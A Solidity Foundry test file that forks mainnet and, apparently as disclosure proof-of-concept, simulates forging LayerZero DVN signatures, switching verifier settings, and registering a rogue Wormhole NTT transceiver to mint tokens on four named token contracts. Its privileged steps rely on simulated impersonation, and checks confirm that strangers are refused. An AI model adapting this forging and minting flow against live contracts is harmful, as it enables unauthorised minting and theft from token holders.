// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address, uint256) external; function warp(uint256) external; function roll(uint256) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function createWallet(uint256) external returns (W memory); function addr(uint256) external returns (address); function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
abstract contract Base {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string s);
    address constant ME = address(0xC0FFEE77);
    function setUp() public virtual { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function sg(uint256 k, bytes32 h) internal returns (bytes memory) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k, h); return abi.encodePacked(r, s, v); }
    function es(bytes32 h) internal pure returns (bytes32) { return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)); }
}


struct EP { uint32 vid; address target; bytes callData; uint256 expiration; bytes signatures; } struct Ul { uint64 c; uint8 rc; uint8 oc; uint8 ot; address[] r; address[] o; } struct Or { uint32 e; bytes32 s; uint64 n; }
interface Dv { function vid() external view returns (uint32); function quorum() external view returns (uint64); function signerSize() external view returns (uint64); function setSigner(address, bool) external; function hashCallData(uint32, address, bytes calldata, uint256) external view returns (bytes32); function quorumChangeAdmin(EP calldata) external; function execute(EP[] calldata) external; }
interface Lb { function getUlnConfig(address, uint32) external view returns (Ul memory); function verify(bytes calldata, bytes32, uint64) external; function commitVerification(bytes calldata, bytes32) external; }
interface En { function getReceiveLibrary(address, uint32) external view returns (address, bool); function inboundNonce(address, uint32, bytes32) external view returns (uint64); function lzReceive(Or calldata, address, bytes32, bytes calldata, bytes calldata) external payable; function delegates(address) external view returns (address); }
interface Oa { function peers(uint32) external view returns (bytes32); function token() external view returns (address); function sharedDecimals() external view returns (uint8); }
abstract contract Lz is Base {
    En constant EP2 = En(0x1a44076050125825900e736c501f859c50fE728c); uint256[] ks; uint256 keys;
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq dvn", i))); }
    function sorted(uint256 n) internal { delete ks; for (uint256 i; i < n; i++) ks.push(k(i)); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function sgn(bytes32 h) internal returns (bytes memory r) { for (uint256 i; i < ks.length; i++) r = abi.encodePacked(r, sg(ks[i], es(h))); }
    mapping(address => bool) set_;
    function forgeDvn(address d, address lib, bytes memory hd, bytes32 ph) internal returns (bool) {
        uint64 q; try Dv(d).quorum() returns (uint64 x) { q = x; } catch { emit log_named_address("  NOT a LayerZero DVN contract", d); return false; }
        sorted(q); uint32 v = Dv(d).vid(); uint256 ex = block.timestamp + 1 days; bytes memory cd; if (!set_[d]) { set_[d] = true; cd = abi.encode(ME); bytes memory sig0 = sgn(Dv(d).hashCallData(v, d, cd, ex)); vm.prank(ME); try Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)) { revert("unlisted keys took a DVN"); } catch {}
        for (uint256 i; i < q; i++) { vm.prank(d); try Dv(d).setSigner(vm.addr(ks[i]), true) {} catch {} } keys += q; vm.prank(ME); Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)); }
        cd = abi.encodeCall(Lb.verify, (hd, ph, type(uint64).max)); EP[] memory p = new EP[](1); p[0] = EP(v, lib, cd, ex, sgn(Dv(d).hashCallData(v, lib, cd, ex))); vm.prank(ME); Dv(d).execute(p); emit log_named_address("  DVN forged", d); emit log_named_uint("    quorum", q); return true; }
    function chosen(Ul memory u) internal pure returns (address[] memory r) { r = new address[](u.r.length + u.ot); for (uint256 i; i < u.r.length; i++) r[i] = u.r[i]; for (uint256 i; i < u.ot; i++) r[u.r.length + i] = u.o[i]; }
    function take(address app, uint32 eid, uint256 want, bool short_) internal returns (uint256 got) {
        T t = T(Oa(app).token()); uint256 held = t.balanceOf(app); uint256 rate = 10 ** (uint256(t.decimals()) - Oa(app).sharedDecimals()); uint256 sd = (want == 0 ? held : want) / rate; emit log_named_uint("held, whole tokens", held / 10 ** t.decimals());
        bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(sd)); got = deliver(app, eid, m, short_, t); }
    function deliver(address app, uint32 eid, bytes memory m, bool short_, T t) internal returns (uint256) {
        bytes32 peer = Oa(app).peers(eid); require(peer != 0, "no peer"); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; (address lib,) = EP2.getReceiveLibrary(app, eid); bytes32 g = keccak256(abi.encodePacked("pq", app, n)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        Ul memory u = Lb(lib).getUlnConfig(app, eid); address[] memory c = chosen(u); emit log_named_uint("required", u.r.length); emit log_named_uint("optional needed", u.ot); keys = 0; bool all_ = true;
        (bool ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); require(!ok, "committed with no proof"); for (uint256 i; i < c.length - (short_ ? 1 : 0); i++) if (!forgeDvn(c[i], lib, hd, ph)) { all_ = false; vm.prank(c[i]); Lb(lib).verify(hd, ph, type(uint64).max); }
        (ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); if (short_) { require(!ok, "one verifier short passed"); emit log("one verifier short: refused"); return 0; } require(ok, "commit"); emit log_named_uint("signer keys forged", keys); emit log_named_uint("every verifier forged from keys", all_ ? 1 : 0);
        uint256 b = t.balanceOf(ME); vm.prank(ME); bytes memory e; (ok, e) = address(EP2).call(abi.encodeCall(En.lzReceive, (Or(eid, peer, n), app, g, m, ""))); if (!ok) emit log_named_bytes("delivery refused", e); uint256 got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals()); return got; }
}

// Forked at block 26,740,000 for #7467 and #7428: whoever may set the verifiers, on two LayerZero and two Wormhole NTT minters, by parithosh:01a25a43-beea
// Run: RPC=<archive node> forge test -vv --match-contract Five7467
struct Nm { bytes32 id; bytes32 sender; bytes payload; } struct Pe { bytes32 peerAddress; uint8 tokenDecimals; }
interface Mg { function owner() external view returns (address); function token() external view returns (address); function setTransceiver(address) external; function getThreshold() external view returns (uint8); function getTransceivers() external view returns (address[] memory); function getPeer(uint16) external view returns (Pe memory); function attestationReceived(uint16, bytes32, Nm calldata) external; }
contract Own { function go(address m, uint16 c, bytes32 p, address to, uint64 a) external { Mg(m).attestationReceived(c, p, Nm(keccak256("pq own"), bytes32(0), abi.encodePacked(bytes4(0x994E5454), uint8(8), a, bytes32(uint256(1)), bytes32(uint256(uint160(to))), uint16(2)))); } }
contract Five7467 is Lz {
    function ntt(address m, uint16 c) internal {
        Own t = new Own(); bytes32 p = Mg(m).getPeer(c).peerAddress; T v = T(Mg(m).token()); uint256 s = v.totalSupply(); emit log_named_uint("transceivers that must approve", Mg(m).getThreshold());
        (bool ok,) = address(t).call(abi.encodeCall(Own.go, (m, c, p, ME, 1e12))); require(!ok, "unlisted transceiver heard"); emit log("before it is listed, the new transceiver is refused");
        (ok,) = m.call(abi.encodeCall(Mg.setTransceiver, (address(t)))); require(!ok, "a stranger listed it"); emit log("a stranger may not list it"); address o = Mg(m).owner(); emit log_named_address("may list it", o); emit log_named_uint("its code, bytes", o.code.length);
        vm.prank(o); Mg(m).setTransceiver(address(t)); emit log_named_uint("transceivers that must approve, after", Mg(m).getThreshold()); t.go(m, c, p, ME, 1e12); uint256 g = v.balanceOf(ME); emit log_named_uint("forger got, whole tokens", g / 10 ** v.decimals()); require(g > 0 && v.totalSupply() == s + g, "not minted"); }
    function test_switch_assdaq() public { ntt(0x3c100D5AfB0dDb41aC0D1e374040B8255b38f78a, 30); }
    function test_switch_keke() public { ntt(0xfd1596754ca56f32C7A170861bC402A22455dDBb, 1); }
    function test_switch_naxi() public { go(0x7488B23f4C26b44eEf2E0766896bE47443e86d79, 30370, address(0xBEEF77)); }
    function test_switch_wnibi() public { go(0x8A47e412a865198b9d5f10fF2e54f788f1696195, 30109, address(0xBEEF77)); }

    struct P { uint32 e; uint32 t; bytes c; }
    function go(address app, uint32 eid, address own) internal {
        address who = EP2.delegates(app); emit log_named_address("may set the verifiers", who); emit log_named_uint("its code, bytes", who.code.length); (address lib,) = EP2.getReceiveLibrary(app, eid); T v = T(Oa(app).token()); uint256 s = v.totalSupply();
        address[] memory r = new address[](1); r[0] = own; P[] memory p = new P[](1); p[0] = P(eid, 2, abi.encode(Ul(1, 1, 255, 0, r, new address[](0))));
        bytes memory cd = abi.encodeWithSignature("setConfig(address,address,(uint32,uint32,bytes)[])", app, lib, p); (bool ok,) = address(EP2).call(cd); require(!ok, "a stranger switched them"); emit log("a stranger may not switch the verifiers");
        vm.prank(who); (ok,) = address(EP2).call(cd); require(ok, "switch"); send(app, eid, own, lib, v, s);
    }
    function send(address app, uint32 eid, address own, address lib, T v, uint256 s) internal {
        bytes32 peer = Oa(app).peers(eid); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; bytes32 g = keccak256("pq setter"); bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(1e10)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        vm.prank(own); Lb(lib).verify(hd, ph, 1); Lb(lib).commitVerification(hd, ph); EP2.lzReceive(Or(eid, peer, n), app, g, m, "");
        emit log_named_uint("forger got, whole tokens", v.balanceOf(ME) / 10 ** v.decimals()); require(v.balanceOf(ME) > 0 && v.totalSupply() == s + v.balanceOf(ME), "not minted");
    }
    function oft(address app, uint32 eid, uint64 sd) internal { T v = T(Oa(app).token()); uint256 s = v.totalSupply(); bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), sd); deliver(app, eid, m, true, v); uint256 g = deliver(app, eid, m, false, v); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", v.totalSupply() - s); require(g > 0, "nothing minted"); }
}
